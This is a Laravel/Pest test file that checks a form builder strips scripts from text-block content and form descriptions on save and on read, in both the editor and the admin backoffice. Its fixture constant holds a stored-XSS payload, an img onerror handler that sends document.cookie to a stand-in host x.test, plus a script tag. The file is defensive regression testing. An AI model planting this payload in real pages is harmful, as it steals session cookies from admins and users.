<?php

use App\Http\Resources\FormResource;
use App\Models\User;
use Illuminate\Support\Facades\Config;
use Illuminate\Support\Facades\DB;

/*
| Text block content is owner HTML that the editor and the backoffice render
| with v-html, not only the public page. A member who saved a script there
| ran it in the workspace admin's editor and in a Formy operator's browser.
*/

const STORED_XSS_PAYLOAD = '<p>שלום</p><img src=x onerror="fetch(\'//x.test/?\'+document.cookie)"><script>alert(1)</script>';

function storedXssTextBlock(): array
{
    return [
        'id' => 'text_block_1',
        'name' => 'Text',
        'type' => 'nf-text',
        'content' => STORED_XSS_PAYLOAD,
    ];
}

function plantRawTextBlock(\App\Models\Forms\Form $form): void
{
    $properties = $form->properties;
    $properties[] = storedXssTextBlock();
    $properties[] = [
        'id' => 'repeater_1',
        'name' => 'Group',
        'type' => 'repeater',
        'repeater' => ['fields' => [array_merge(storedXssTextBlock(), ['id' => 'text_block_child'])]],
    ];
    // Written past the model and the validator, like a row saved before
    // purification on save existed.
    DB::table('forms')->where('id', $form->id)->update([
        'properties' => json_encode($properties),
        'description' => STORED_XSS_PAYLOAD,
    ]);
}

function expectNoScript(string $html): void
{
    expect($html)->not->toContain('onerror')
        ->and($html)->not->toContain('<script')
        ->and($html)->toContain('שלום');
}

it('stores text block content purified on save', function () {
    $user = $this->actingAsProUser();
    $workspace = $this->createUserWorkspace($user);
    $form = $this->createForm($user, $workspace);

    $payload = (new FormResource($form))->toArray(request());
    $payload['properties'][] = storedXssTextBlock();

    $this->putJson(route('open.forms.update', $form), $payload, ['If-Match' => $form->definitionEtag()])
        ->assertSuccessful();

    $form->refresh();
    $block = collect($form->properties)->firstWhere('id', 'text_block_1');
    expectNoScript($block['content']);
});

it('purifies text blocks stored earlier when the editor reads the form', function () {
    $user = $this->actingAsProUser();
    $workspace = $this->createUserWorkspace($user);
    $form = $this->createForm($user, $workspace);
    plantRawTextBlock($form);

    $read = $this->getJson(route('open.forms.show', $form->slug))->assertOk()->json();

    $properties = collect($read['properties']);
    expectNoScript($properties->firstWhere('id', 'text_block_1')['content']);
    expectNoScript($properties->firstWhere('id', 'repeater_1')['repeater']['fields'][0]['content']);
    expectNoScript($read['description']);
});

it('purifies text blocks stored earlier when a Formy operator opens the form', function () {
    Config::set('opnform.admin_emails', ['xss-admin@example.com']);
    Config::set('opnform.moderator_emails', ['xss-admin@example.com']);
    $admin = User::factory()->create(['email' => 'xss-admin@example.com']);
    $owner = User::factory()->create();
    $form = $this->createForm($owner, $this->createUserWorkspace($owner));
    plantRawTextBlock($form);

    $read = $this->actingAs($admin)
        ->getJson(route('admin.backoffice.forms.show', $form->slug))
        ->assertSuccessful()
        ->json();

    expectNoScript(collect($read['properties'])->firstWhere('id', 'text_block_1')['content']);
    expectNoScript($read['description']);
});
